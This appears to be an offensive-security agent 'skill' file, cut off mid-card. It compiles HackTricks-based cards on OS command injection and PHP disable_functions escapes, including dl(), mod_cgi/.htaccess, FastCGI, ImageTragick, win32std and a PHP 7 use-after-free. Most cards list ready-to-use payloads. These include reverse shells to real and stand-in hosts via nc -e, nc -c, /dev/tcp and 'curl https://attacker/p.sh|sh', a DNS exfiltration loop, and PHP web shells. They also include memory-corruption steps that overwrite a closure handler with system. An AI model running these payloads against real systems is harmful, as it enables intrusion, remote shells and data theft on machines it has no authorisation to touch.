---
name: command-injection
description: OS command injection and PHP disable_functions/safe_mode escapes. Covers shell-metacharacter injection into system()/exec/popen sinks, argument injection, and regaining native command execution despite disable_functions (dl(), mod_cgi + .htaccess, raw FastCGI param injection, LD_PRELOAD, /proc/self/mem GOT overwrite, bundled perl/win32std/imagick extensions). Triggers: parameters reaching a shell call, hardened PHP with disabled builtins, delegate/coder pipelines. Use when input reaches an OS command or you must break out of a PHP sandbox to the shell.
---

# command-injection — consolidated hunting skill

> **Consolidated skill (card-built).** Folded from the methodology/cards/vuln library; card sources are cited inline. The cards directory under the engagement tree is left intact.

# ═══ Technique cards (folded from methodology/cards/vuln) ═══

**This skill covers OS command injection into shell-backed sinks and the full family of PHP `disable_functions` / `safe_mode` / `open_basedir` escapes used to regain native command execution from inside a hardened PHP worker.**

**Map of the cards below** (grouped by how they reach the OS):

- **1 — Shell-sink injection (start here)**
  - *OS Command Injection* — metacharacter, argv/option, second-order/log-poisoning, and blind time/DNS exfil against `system()/exec/popen` sinks. The only card that is pure command injection; all others are PHP-sandbox escapes.
- **2 — Escape by loading/abusing a native extension (in-process exec)**
  - *dl() dynamic extension load* — compile an ABI-matched `.so`/`.dll`, `dl()` it, call its exec wrapper.
  - *PHP-FPM / FastCGI* — raw FastCGI param injection → `auto_prepend_file` + load a malicious `.so`.
  - *perl extension (CVE-2007-4596)* — embedded Perl interpreter runs outside all PHP policy.
  - *ImageTragick / Imagick (<3.3.0)* — delegate/MVG metacharacter injection via the ImageMagick backend.
  - *win32std ext (PHP 5.2.3, Win)* — `win_shell_execute()` spawns `cmd.exe`.
- **3 — Escape by tampering with native memory**
  - */proc/self/mem GOT overwrite* — rewrite `open@plt` → `system`.
  - *PHP 7.0–7.4 *nix UAF* — `debug_backtrace()` use-after-free overwrites a closure handler with `zif_system`.
- **4 — Escape by running outside the interpreter + legacy safe_mode**
  - *mod_cgi + .htaccess* — register a CGI handler so the file runs outside PHP.
  - *Legacy safe_mode bypasses* — Windows backslash path, `srpath://`, `proc_open` + `LD_PRELOAD`.

**Overlap & dedup (content stays; this only guides reading):**
- *dl()* is **primary** for the "compile an ABI-matched extension and load it" step; *PHP-FPM/FastCGI* is **supplementary** — same final `.so` load, different delivery vector.
- */proc/self/mem* is the **canonical** native-handler-overwrite primitive; *PHP 7.0–7.4 UAF* is a version-specific instance of the same idea.
- *win32std* and the safe_mode half of *perl* are **near-duplicates** of *Legacy safe_mode bypasses* — treat the legacy card as the canonical safe_mode register, the other two as extension-specific entries.

## Cross-references (full text lives in the sibling skill)

- `cgi.md` — primary home: `rce` skill
- `disable_functions-php-5.2.4-ioncube-extension-exploit.md` — primary home: `file-inclusion` skill
- `imagemagick-security.md` — primary home: `rce` skill
- `pocs-and-polygloths-cheatsheet.md` — primary home: `misc` skill
- `server-side-javascript-injection.md` — primary home: `rce` skill
- `web-vulns-list.md` — primary home: `misc` skill

## Cards

<!-- card:command-injection.md -->
### ▸ OS Command Injection
*source: `methodology/cards/vuln/command-injection.md`*

# OS Command Injection

`pentesting-web/command-injection.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/command-injection.md)

> Executing arbitrary OS commands by breaking into a shell-backed sink via metacharacters, argv/option injection without metacharacters, second-order/log-poisoning sinks, parser-vs-shell boundary flaws, and JVM diagnostic callbacks — with blind time/DNS exfiltration and filter bypasses.

## Fire when you see (fingerprints)
- Params named cmd/exec/command/execute/ping/query/code/do/func/arg/load/process/run/print etc.
- Features invoking system utilities: ping/traceroute/nslookup UI, backup/restore forms, document/PDF converters, cert upload/validation
- Node.js child_process.exec / PHP proc_open / Ruby IO.popen / Perl backticks / C system()/popen() in source
- Centralized CGI dispatchers (/cgi-bin/cstecgi.cgi with topicurl= selector)
- Admin 'rule engine' evaluating PHP-like rules (runkit/runkit7 loaded)
- JVM arg sinks: _JAVA_OPTIONS, AdditionalJavaArguments, launcher config files
- ExifTool / Gotenberg metadata writers; RewriteMap bash helpers doing arithmetic ([[ $a -gt $b ]])


## Detection
- Inject chaining operators and observe both outputs: ls||id, ls|id, ls&&id, ls%0Aid, ls%0abash%09-c%09"id"%0a
- Blind time-based: if [ $(whoami|cut -c 1) == s ]; then sleep 5; fi — char-by-char
- Blind DNS exfil: for i in $(ls /); do host "$i.<token>.d.zhack.ca"; done; dnsbin.zhack.ca / pingb.in
- Numeric-prefix bypass probe (NetMRI): saml_id=1%26http://$(whoami)
- RewriteMap bash arithmetic probe: ?st=theValue&h=gPath['sleep 5'] → ~5s delay
- Second-order: trace unauth log writer → scheduled privileged reader → later shell sink; immediate HTTP response is NOT proof
- White-box Semgrep taint rule request.args.get → os.system (project-specific source→sink)


## Exploitation
- Metacharacter injection into shell string: ; | || && & backticks $() newline %0A tab
- runkit RCE: runkit_function_redefine('checkBid','$bid','system($_GET["cmd"]); return true;') — stored rule becomes persistent RCE
- Node exec vs execFile: user input interpolated into exec() template string spawns /bin/sh -c (Synology Photos unauth WebSocket → id_user → exec RCE, Pwn2Own 2024)
- Stored email with shell syntax surviving email validator (Savane): a`touch${IFS}/tmp/x`@attacker.example then Test GPG keys consumes it in proc_open string
- Restored-config → privileged Perl backtick (Barracuda ESG): system_timezone value UTC#';id;# closes quoted sed, runs as root via sudo fix_tz.pl
- Second-order log-poisoning (NetScaler): poison log line 'NSPPE-00;id>/tmp/proof;' → monitoring script interpolates into backtick find → RCE
- PEM preamble in shell-backed cert validation (Cisco SSM Dirty Cert): $(...)\n prepended to intermediate_certificate survives parse, reaches echo "$cert"|openssl via execSync
- Argument/option injection (leading hyphen, no shell): ping -f / -c 100000 DoS; curl -o /tmp/x or -K <url>; tcpdump -G 1 -W 1 -z /path/script.sh post-rotate exec; topicurl handler ¶m=-n
- ExifTool line-delimited option injection (Gotenberg): newline in JSON metadata key creates -if Perl-eval argument line
- JVM diagnostic callback RCE: -XX:MaxMetaspaceSize=16m -XX:OnOutOfMemoryError="<cmd>" forces OOM then runs command, no metacharacters
- Relative-path traversal in executable selection (PaperCut Scan to Fax): faxProviderModel=..%5C..%5CWindows%5CSystem32%5Ccmd resolves cmd.exe outside connector dir
- PaperCut SetupCompleted auth bypass → enable print scripting (print.script.sandboxed=N) → java.lang.Runtime.getRuntime().exec(cmd) outside printJobHook


## Escalation
- Web-context RCE → stage reverse shell (wget/nc/base64-decode-chmod-exec) or two-step payload when pipes unsupported
- Stored/second-order primitive → persistent or root RCE when the later sink runs under sudo/privileged job
- Argv injection file-write (curl -o, tcpdump -z) → drop/exec payload → full RCE
- JVM OnOutOfMemoryError runs at launcher integrity level → privilege retained


## Bypasses
- %0A (newline) recommended to execute both commands; %09 tab + bash -c
- ${IFS} / ${LS_COLORS:10:1} supply whitespace when spaces filtered or rejected by validators
- Bash arithmetic contexts re-tokenize unknown tokens as variable/array identifiers → bypass metacharacter filters
- Numeric-prefix / email / PEM validators pass the dangerous remainder because parse != original-string use
- Windows: powershell C:**2\n??e*d.*? (notepad), @^p^o^w^e^r^shell caret-escaping (calc)
- -- end-of-options abuse against naive mitigations; leading-hyphen needs no metacharacters


## Payloads
```
ls%0abash%09-c%09"id"%0a
vuln=127.0.0.1%0anohup nc -e /bin/bash 51.15.192.49 80
/webui/application/get_saml_request?saml_id=1%26http://$(whoami)
curl -k "https://TARGET/mifs/c/appstore/fob/ANY?st=theValue&h=gPath['sleep 5']"
topicurl=setEasyMeshAgentCfg&agentName=;id;
-XX:MaxMetaspaceSize=16m -XX:OnOutOfMemoryError="/bin/sh -c 'curl https://attacker/p.sh|sh'"
faxProviderModel=..%5C..%5C..%5C..%5C..%5C..%5C..%5C..%5CWindows%5CSystem32%5Ccmd
intermediate_certificate = '$(id > /served/output.txt 2>&1)\n' + ca_pem
```


## Tools
- PayloadsAllTheThings Command Injection
- dnsbin (dnsbin.zhack.ca), pingb.in — OOB DNS exfil
- Horizon3 CVE-2023-27350.py (PaperCut auth bypass + scripting automation, via proxychains)
- Semgrep taint mode (white-box source→sink)
- Auto_Wordlists command_injection.txt


## Notes
- exec()/proc_open()(string form)/popen()/system()/IO.popen spawn a shell; execFile/spawn-without-shell with argv array is the safe form but still vulnerable to option injection
- Parsing/validating input does NOT sanitize the original raw string reused in a shell
- Second-order sinks require tracing to the privileged reader; an immediate response proves nothing
- Argument injection needs no shell metacharacters — many tools parse any arg starting with -/--


## Related
- pentesting-web/server-side-javascript-injection.md
- linux-hardening/linux-basics/bypass-linux-restrictions/
- network-services-pentesting/pentesting-web/code-review-tools.md (Semgrep taint)
- pentesting-web/file-upload/ (filename→shell, backup-restore config write)
- pentesting-web/websocket-attacks.md (localhost WS → JVM flags)
- network-services-pentesting/pentesting-web/citrix-netscaler.md
- network-services-pentesting/pentesting-web/apache-tapestry.md



## Added from completeness review (2026-12-03)
_Primitives the adversarial card-vs-raw review found worth surfacing (the full page is in `knowledge/raw/`):_

- Uploaded-filename-to-shell-converter technique (SPIP odt2spip, ref [23]) is weakened. Raw gives the decisive insight: trace the SAVED FILENAME (not the uploaded content) into the converter command builder; addslashes() + literal-space escaping did NOT neutralize shell metachars; the native .odt bypasses conversion while OTHER accepted formats reach the shell-backed converter, so enumerate which extensions actually hit the sink. Card only hints via fingerprint 'document/PDF converters' and a Related link; add it as its own exploitation bullet.
- Related second-order log-to-shell sink families are dropped: SMTP log poisoning via Zimbra monitoring, privileged incron log processing, and Logstash file-input feeding a dynamic command output (raw line 250). Card keeps only the NetScaler example; a hunter would miss these parallel surfaces for the same primitive.

---

<!-- card:disable_functions-bypass-dl-function.md -->
### ▸ disable_functions Bypass via dl()
*source: `methodology/cards/vuln/disable_functions-bypass-dl-function.md`*

# disable_functions Bypass via dl()

`network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/disable_functions-bypass-dl-function.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/disable_functions-bypass-dl-function.md)

> PHP's dl() loads a shared extension at runtime; an attacker-built native module exporting a command-exec function (wrapping execve/system) bypasses disable_functions, but it is only reachable on CLI/embed/CGI-cmdline SAPIs and requires writing a matching .so/.dll into extension_dir.

## Fire when you see (fingerprints)
- phpinfo / foothold output: PHP_SAPI value of cli, embed, or cgi-from-cmdline (NOT fpm-fcgi / apache2handler)
- dl() present and not in disable_functions; enable_dl allows dynamic loading
- Writable extension_dir path
- Known PHP_VERSION, architecture, debug/non-debug, ZTS/NTS, ZEND_MODULE_API_NO from phpinfo


## Detection
- Run triage PHP: phpinfo(); echo PHP_VERSION, php_sapi_name(), PHP_ZTS, PHP_INT_SIZE*8, ini_get('enable_dl'), ini_get('extension_dir'), ini_get('disable_functions')
- Confirm whether dl is absent because disabled vs because SAPI does not support it
- If PHP_SAPI is fpm-fcgi or apache2handler, dl() is usually a dead end for web exploitation — check SAPI BEFORE building a payload
- Do not trust function_exists('dl')==true from old writeups; validate the live SAPI


## Exploitation
- Build malicious PHP extension matching victim build: phpize && ./configure && make (shared object under modules/)
- Export a PHP function e.g. bypass_exec($cmd) that wraps native command execution (execve/system)
- Upload compiled module into extension_dir, then: if(!extension_loaded('bypass')) dl('bypass.so'); echo bypass_exec($_GET['cmd']);
- Extension code runs inside the PHP process once loaded


## Escalation
- Loaded native extension executes arbitrary native code in-process -> full command execution bypassing disable_functions and open_basedir


## Bypasses
- dl() bypass is the primitive itself (loads native ext to regain exec); if not viable, fall back to FPM/FastCGI, LD_PRELOAD, or module/version-specific bypasses


## Payloads
```
dl('bypass.so'); echo bypass_exec($_GET['cmd']);
Windows variant: dl('bypass.dll')
```


## Tools
- phpize
- ./configure
- make
- gcc toolchain matching victim ABI


## Notes
- dl() only available for CLI and embed SAPIs, and CGI SAPI run from command line — usually NOT available in normal PHP-FPM/mod_php web requests
- Biggest bottleneck: need write access to extension_dir (arbitrary upload to /uploads is not enough) — exploitable in CTFs/weak labs, shared-hosting/container misconfig, a separate file-write primitive reaching extension_dir, or post-exploitation
- Module must match OS/CPU arch, libc/toolchain, ZEND_MODULE_API_NO, debug-vs-nondebug, ZTS-vs-NTS — mismatch fails or crashes (a failed dl() may kill the PHP worker)
- enable_dl is INI_SYSTEM and deprecated as of PHP 8.3.0 — usually cannot flip at runtime
- open_basedir is not the real barrier here; landing a valid .so in the extension load path is
- PHP 8+: disabled functions removed from function table, so userland enumeration differs from old posts


## Related
- README.md (broader module/version-dependent disable_functions bypasses)

---

<!-- card:disable_functions-bypass-imagick-less-than-3.3.0-php-greater-than-5.4-exploit.md -->
### ▸ ImageTragick Imagick disable_functions Bypass
*source: `methodology/cards/vuln/disable_functions-bypass-imagick-less-than-3.3.0-php-greater-than-5.4-exploit.md`*

# ImageTragick Imagick disable_functions Bypass

`network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/disable_functions-bypass-imagick-less-than-3.3.0-php-greater-than-5.4-exploit.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/disable_functions-bypass-imagick-less-than-3.3.0-php-greater-than-5.4-exploit.md)

> A vulnerable ImageMagick backend reachable through PHP Imagick lets injected shell metacharacters in MVG/delegate content execute OS commands outside PHP's function dispatch, bypassing disable_functions and open_basedir.

## Fire when you see (fingerprints)
- PHP Imagick extension present (Imagick <= 3.3.0, PHP >= 5.4 for original PoC)
- ImageMagick backend before 6.9.3-10 or 7.x before 7.0.1-1 (CVE-2016-3714)
- Image-processing feature accepting uploaded/fetched images (thumbnailer, avatar, converter)
- convert -list policy shows MVG/URL/VIDEO/TEXT/PS/HTTPS coders/delegates still enabled
- phpinfo / Imagick::getVersion exposing vulnerable versions


## Detection
- php -r 'echo phpversion(); echo Imagick::getVersion()["versionString"];'
- convert -version | head -1 for ImageMagick version
- convert -list policy | grep -iE 'mvg|https|video|text' to see dangerous coders enabled
- Use a harmless marker command (id; uname -a) in an isolated lab; an enabled coder is attack surface, not proof
- Check backend package against vendor advisory (distro backports) rather than lexical version compare


## Exploitation
- Write an MVG script setting fill to an external URL with shell metacharacters that escape into the delegate command: fill 'url(https://example.com/x.jpg"|$cmd >$tmp")'
- Load via Imagick::readImage()/readImageBlob() which invokes convert(1); read command output from a temp sink file
- 2023 video coder variant: image over ... 'vid:dummy.mov" -define video:pixel-format="rgba`uname -a > /tmp/pwned`" " dummy' (issue #6338)
- CVE-2020-29599: injection via unsanitized PDF -authenticate value
- Impact checks: write webshell to /var/www/html/shell.php, reverse shell bash -c 'bash -i >& /dev/tcp/attacker/4444 0>&1', enumerate id/uname/cat /etc/passwd


## Escalation
- Command runs as the web/convert process user; web-shell write gives persistent RCE outside open_basedir
- Bypasses disable_functions entirely since the delegate is a separate already-started process


## Bypasses
- disable_functions bypassed: injected command is not a PHP exec/system call
- open_basedir governs only PHP's own FS ops, not the delegate process
- safe_mode is historical (removed in PHP 5.4)


## Payloads
```
MVG: push graphic-context / viewbox 0 0 640 480 / fill 'url(https://example.com/x.jpg"|id >$tmp")' / pop graphic-context
video variant: push graphic-context / image over 0,0 0,0 'vid:dummy.mov" -define video:pixel-format="rgba`uname -a > /tmp/pwned`" " dummy' / pop graphic-context
```


## Tools
- Imagick (PHP)
- convert/magick (ImageMagick)
- curl


## Notes
- Neither a current PHP version nor Imagick version alone proves exposure; backend ImageMagick version + delegate config + active policy.xml determine reachability
- Mitigate via policy.xml denying delegate rights=none pattern=* and coders MVG/MSL/URL/VIDEO/PS/TEXT (last matching rule wins; default is allow-unless-denied)
- ps:/text: retained as coder-family leads but are NOT alternate names for CVE-2020-29599 (which is PDF -authenticate)


## Related
- CVE-2016-3714 ImageTragick
- CVE-2020-29599
- ImageMagick issue #6338
- php-useful-functions-disable_functions-open_basedir-bypass

---

<!-- card:disable_functions-bypass-mod_cgi.md -->
### ▸ PHP disable_functions Bypass via mod_cgi + .htaccess
*source: `methodology/cards/vuln/disable_functions-bypass-mod_cgi.md`*

# PHP disable_functions Bypass via mod_cgi + .htaccess

`network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/disable_functions-bypass-mod_cgi.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/disable_functions-bypass-mod_cgi.md)

> When Apache has mod_cgi and the attacker can write .htaccess plus a file in a web dir, registering a new CGI handler executes that file outside the PHP interpreter, bypassing disable_functions.

## Fire when you see (fingerprints)
- Apache serving PHP with mod_cgi enabled (check in_array('mod_cgi', apache_get_modules()))
- Web-accessible directory is writable (is_writable('.'))
- .htaccess overrides honored (AllowOverride permits Options/AddHandler)
- disable_functions set so normal PHP command execution is blocked
- PHP has file-write primitive (file_put_contents) but no exec


## Detection
- Append 'SetEnv HTACCESS on' to .htaccess, redirect, and re-check $_SERVER['HTACCESS'] to confirm .htaccess is honored
- Check mod_cgi loaded, directory writable, and htaccess working — all three required
- PoC reports each prerequisite before attempting execution


## Exploitation
- Write .htaccess with 'Options +ExecCGI' and 'AddHandler cgi-script .dizzle' to register a custom CGI extension
- Write a shell script (e.g. shell.dizzle) starting with #!/bin/bash and emitting 'Content-Type: text/html\n\n' CGI header
- chmod the script 777
- Invoke the script via HTTP (e.g. <img src='shell.dizzle'>) so Apache runs it through mod_cgi outside PHP, bypassing disable_functions


## Escalation
- Reverse shell: script runs nc -c '/bin/bash' ATTACKER_IP 4444
- Arbitrary OS command execution as the Apache user, free of PHP's disable_functions


## Bypasses
- disable_functions (code runs as a CGI script, not under the PHP interpreter)


## Payloads
```
Options +ExecCGI\nAddHandler cgi-script .dizzle  (written to .htaccess)
#!/bin/bash\necho -ne "Content-Type: text/html\\n\\n"\nnc -c '/bin/bash' 172.16.15.1 4444  (shell.dizzle)
```


## Tools
- mod_cgi
- Apache .htaccess AddHandler cgi-script
- netcat (nc)


## Notes
- PoC backs up original .htaccess to .htaccess.bak before overwriting
- Requires all three: mod_cgi enabled, writable dir, .htaccess honored — script aborts otherwise


## Related
- PHP disable_functions / open_basedir bypass family
- Apache .htaccess abuse
- Web shell upload

---

<!-- card:disable_functions-bypass-php-5.2.3-win32std-ext-protections-bypass.md -->
### ▸ PHP 5.2.3 Win32std ext Protections Bypass
*source: `methodology/cards/vuln/disable_functions-bypass-php-5.2.3-win32std-ext-protections-bypass.md`*

# PHP 5.2.3 Win32std ext Protections Bypass

`network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/disable_functions-bypass-php-5.2.3-win32std-ext-protections-bypass.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/disable_functions-bypass-php-5.2.3-win32std-ext-protections-bypass.md)

> A legacy Windows-only disable_functions/safe_mode bypass that abuses the win32std PECL extension's win_shell_execute() to spawn processes (e.g. cmd.exe) outside PHP's disabled builtin set.

## Fire when you see (fingerprints)
- Windows PHP target, very old branch where safe_mode still exists (PoC tested on PHP 5.2.3 / Windows XP SP2)
- phpinfo() or extension list shows win32std loaded
- disable_functions blocks system/exec etc. but win_shell_execute is still exported
- get_extension_funcs('win32std') includes win_shell_execute (NOT just win_beep/win_play_wav/win_create_link)


## Detection
- var_dump(extension_loaded('win32std'));
- print_r(get_extension_funcs('win32std'));
- var_dump(function_exists('win_shell_execute'));
- Sanity-check that normal execution is blocked: system("cmd.exe"); should fail while win_shell_execute still runs


## Exploitation
- Call win_shell_execute to launch an absolute or relative path to cmd.exe: win_shell_execute("..\\..\\..\\..\\windows\\system32\\cmd.exe");
- win_shell_execute(string absolute_path[, string action, string args, string dir]) wraps Windows shell actions, reaching the OS outside the disabled builtin set
- For command OUTPUT (the function returns only a bool), redirect stdout/stderr to a writable file and read it back with file_get_contents()


## Escalation
- Process runs as the web-server identity (IUSR, apache, LocalSystem, service account) — impact scales with that token
- Drop a one-shot .bat or PowerShell command into a writable dir and use redirection for exfiltration; child process file access is bound by OS perms, not PHP open_basedir


## Bypasses
- disable_functions only blocks explicitly listed PHP internals; a third-party extension helper reaching the OS is outside that set unless the admin removes the extension or blocks the exact entry point
- Bypasses safe_mode and open_basedir for the spawned child since OS permissions, not PHP, govern it


## Payloads
```
win_shell_execute("..\\..\\..\\..\\windows\\system32\\cmd.exe");
win_shell_execute('C:\\Windows\\System32\\cmd.exe','','/c (whoami && hostname) > "C:\\Windows\\Temp\\ht-win32std.txt" 2>&1','C:\\Windows\\Temp');
echo nl2br(htmlentities(@file_get_contents($tmp)));
```


## Tools
- win32std PECL extension (win_shell_execute)
- shinnai PoC (Exploit-DB mirror 4218)


## Notes
- Common false positive: seeing win32std and assuming RCE — verify win_shell_execute is actually exported; PHP7/8 community forks may drop it
- win32std PECL package was 1.0 beta (2003), now unmaintained
- Legacy/CTF/abandoned-hosting relevance only; safe_mode was removed in later PHP
- On modern Windows PHP the relevant pivot is usually a different bug, e.g. CVE-2024-4577 PHP-CGI argument injection


## Related
- disable_functions / open_basedir bypass parent (README.md)
- legacy-php-safe-mode-bypasses.md (Windows PHP 5.2.9 command-path bypass)
- CVE-2024-4577 PHP-CGI argument injection (DEVCORE)
- disable_functions-bypass-php-7.0-7.4-nix-only.md

---

<!-- card:disable_functions-bypass-php-7.0-7.4-nix-only.md -->
### ▸ disable_functions bypass - PHP 7.0-7.4 (*nix only)
*source: `methodology/cards/vuln/disable_functions-bypass-php-7.0-7.4-nix-only.md`*

# disable_functions bypass - PHP 7.0-7.4 (*nix only)

`network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/disable_functions-bypass-php-7.0-7.4-nix-only.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/disable_functions-bypass-php-7.0-7.4-nix-only.md)

> A memory-corruption PoC that abuses a debug_backtrace() use-after-free (PHP bug 76047) in PHP 7.0-7.4 on Linux to overwrite an internal closure function handler with zif_system, giving command execution despite disable_functions.

## Fire when you see (fingerprints)
- PHP version banner 7.0, 7.1, 7.2, 7.3 or 7.4 on a *nix/Linux host (X-Powered-By: PHP/7.x, phpinfo)
- disable_functions in php.ini blocks system/exec/shell_exec/passthru etc. but you can still write/run arbitrary PHP (webshell, file upload, LFI-to-PHP, deserialization gadget)
- Linux target (PoC die()s on PHP_OS containing 'WIN')
- opcache present (exploit uses str_shuffle to defeat string interning)


## Detection
- Confirm you have arbitrary PHP execution but OS command functions are disabled: var_dump(ini_get('disable_functions'));
- Confirm PHP major/minor version with phpversion()/PHP_VERSION and that PHP_OS is not Windows
- Run the PoC calling pwn('uname -a') and observe command output rendered in the response


## Exploitation
- Drop the mm0r1 php7-backtrace-bypass exploit.php as a PHP payload (webshell, upload, include, or unserialize gadget chain) and call pwn("<cmd>")
- Mechanics: Vuln::__destruct unsets $this->a then grabs (new Exception)->getTrace() to retain a reference to a freed zend_string (UAF); Helper object is reclaimed into the freed slot to build arbitrary read/write (leak()/write() over $abc / $helper->a)
- Walk the ELF of the PHP binary in memory (parse_elf) to locate basic_functions table, then get_system() to resolve zif_system's address
- Craft a fake closure object inside $abc, set internal func type (offset 0xd0+0x38 = 1) and internal func handler (offset 0xd0+0x68 = zif_system), then invoke ($helper->b)($cmd) to run system($cmd)


## Escalation
- Command execution as the web-server account -> drop a persistent shell, read app secrets/DB creds, pivot
- If UAF fails, increase $n_alloc (default 10) to improve heap grooming reliability


## Bypasses
- Defeats disable_functions entirely by replacing an internal handler rather than calling a blocked builtin
- str_shuffle(str_repeat('A',79)) prevents opcache interning the trigger string so the UAF buffer is uniquely allocatable
- Dual backtrace path: (new Exception)->getTrace() for PHP<7.4, debug_backtrace() fallback when args missing on PHP>=7.4


## Payloads
```
pwn("uname -a");
write($abc, 0xd0 + 0x38, 1, 4); // internal func type
write($abc, 0xd0 + 0x68, $zif_system); // internal func handler
($helper->b)($cmd);
```


## Tools
- mm0r1/exploits php7-backtrace-bypass exploit.php


## Notes
- Historical PoC (dated 30/01/2020); memory layout, build options and distro patches affect reliability
- Reference implementation only — not destructive by itself but runs arbitrary OS commands, so treat as REFERENCE/operator-fire on real targets
- Bug: https://bugs.php.net/bug.php?id=76047


## Related
- disable_functions / open_basedir bypass parent (README.md)
- disable_functions-bypass-php-5.2.3-win32std-ext-protections-bypass.md
- LFI/file-upload/deserialization as the delivery primitive for the PHP payload

---

<!-- card:disable_functions-bypass-php-fpm-fastcgi.md -->
### ▸ disable_functions Bypass via PHP-FPM / FastCGI
*source: `methodology/cards/vuln/disable_functions-bypass-php-fpm-fastcgi.md`*

# disable_functions Bypass via PHP-FPM / FastCGI

`network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/disable_functions-bypass-php-fpm-fastcgi.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/disable_functions-bypass-php-fpm-fastcgi.md)

> Speaking raw FastCGI directly to a PHP-FPM listener lets an attacker inject PHP directives (auto_prepend_file, open_basedir) and load a malicious extension to achieve code execution even when disable_functions blocks system/exec.

## Fire when you see (fingerprints)
- PHP-FPM worker listening on TCP 127.0.0.1:9000 or a Unix socket /var/run/php/php-fpm.sock (e.g. php7.0-fpm.sock)
- SSRF primitive that supports gopher:// (reach backend FastCGI)
- phpinfo() output showing disable_functions populated but PHP-FPM reachable
- nginx/web server fronting php-fpm with fastcgi_pass misconfig allowing direct backend reach
- FastCGI parameters PHP_VALUE / PHP_ADMIN_VALUE in scope


## Detection
- Enumerate/reach a FastCGI listener on 127.0.0.1:9000 or a readable/writable Unix socket
- Confirm you can speak raw FastCGI (direct TCP, socket, gopher:// SSRF, or proxy misconfig)
- Confirm a valid SCRIPT_FILENAME that the pool can execute
- Check phpinfo() for disable_functions, PHP version/build, extension_dir (but note phpinfo can misrepresent actual enforcement of disable_functions)


## Exploitation
- Gopherus to generate a FastCGI payload for the listener and inject FastCGI params (useful to set auto_prepend_file and relax open_basedir, NOT to clear disable_functions)
- PHP FCGIClient class (Pierrick Charron) with crafted PHP_VALUE: 'disable_functions= \nallow_url_include=On\nopen_basedir=/\nauto_prepend_file=php://input' plus POST body carrying PHP payload
- FuckFastcgi (w181496 / BorelEnzo fork): load attacker-controlled PHP extension via extension_dir + extension inside PHP_ADMIN_VALUE to get RCE despite disabled functions
- BorelEnzo pure-PHP variant abusing sendmail_path instead of a .so (needs mail() callable + local MTA path)
- CVE-2019-11043 PHP-FPM RCE via phuip-fpizdam


## Escalation
- FastCGI param injection -> auto_prepend_file=php://input -> arbitrary PHP execution within disable_functions constraints
- Load malicious .so extension via PHP_ADMIN_VALUE extension/extension_dir -> full RCE bypassing disable_functions entirely
- open_basedir relaxed to / -> arbitrary file read across filesystem


## Bypasses
- PHP_VALUE disable_functions= does NOT reliably re-enable disabled functions (disable_functions is INI_SYSTEM; php_value/php_admin_value will not overwrite it per PHP-FPM docs)
- phpinfo() may show empty disable_functions while enforcement still blocks calls - misleading oracle
- Real path to RCE is loading an external extension, not clearing disable_functions


## Payloads
```
$php_value = "disable_functions = \nallow_url_include = On\nopen_basedir = /\nauto_prepend_file = php://input";
PHP_ADMIN_VALUE with extension_dir=<writable> and extension=<malicious.so>
$code = "<?php system($_REQUEST['command']); phpinfo(); ?>" delivered as POST body with auto_prepend_file=php://input
fsockopen("unix:///var/run/php/php7.0-fpm.sock",...) + fwrite base64-decoded FastCGI record
```


## Tools
- Gopherus (https://github.com/tarunkant/Gopherus)
- FuckFastcgi (https://github.com/w181496/FuckFastcgi and BorelEnzo/FuckFastcgi fork)
- phuip-fpizdam (CVE-2019-11043)
- Vulhub CVE-2019-11043 docker env
- CyberChef (URL Decode -> To Base64 for payload prep)


## Notes
- Author doubts PHP_VALUE disable_functions clearing works in modern PHP-FPM; extension-loading (FuckFastcgi) is the reliable RCE path
- NOTE: malicious extension must be recompiled against the exact PHP version/build the server uses (check phpinfo)
- Real targets also need a writable location for the .so and a request path where the pool executes the chosen SCRIPT_FILENAME
- PHP 8+ : old sample extensions using TSRMLS_CC need adjustment


## Related
- 9000-pentesting-fastcgi.md
- php-useful-functions-disable_functions-open_basedir-bypass

---

<!-- card:disable_functions-bypass-php-perl-extension-safe_mode-bypass-exploit.md -->
### ▸ PHP perl Extension disable_functions / open_basedir / safe_mode Bypass (CVE-2007-4596)
*source: `methodology/cards/vuln/disable_functions-bypass-php-perl-extension-safe_mode-bypass-exploit.md`*

# PHP perl Extension disable_functions / open_basedir / safe_mode Bypass (CVE-2007-4596)

`network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/disable_functions-bypass-php-perl-extension-safe_mode-bypass-exploit.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/disable_functions-bypass-php-perl-extension-safe_mode-bypass-exploit.md)

> The legacy PHP 'perl' extension embeds a Perl interpreter that runs outside safe_mode, disable_functions and open_basedir, giving command execution and arbitrary filesystem access from inside the PHP worker.

## Fire when you see (fingerprints)
- extension_loaded('perl') true / 'perl' in get_loaded_extensions()
- perl.so (Linux) / php_perl.dll (Windows) loaded; new perl() object available
- Legacy shared hosting / PHP 5.x with safe_mode (removed in PHP 5.4)
- PHP-CGI exposed on vulnerable Windows best-fit locales (CVE-2024-4577)


## Detection
- var_dump(extension_loaded('perl')); or print_r(get_loaded_extensions());
- NetJackal PoC page that runs $perl->eval("system('".$_GET['cmd']."')")


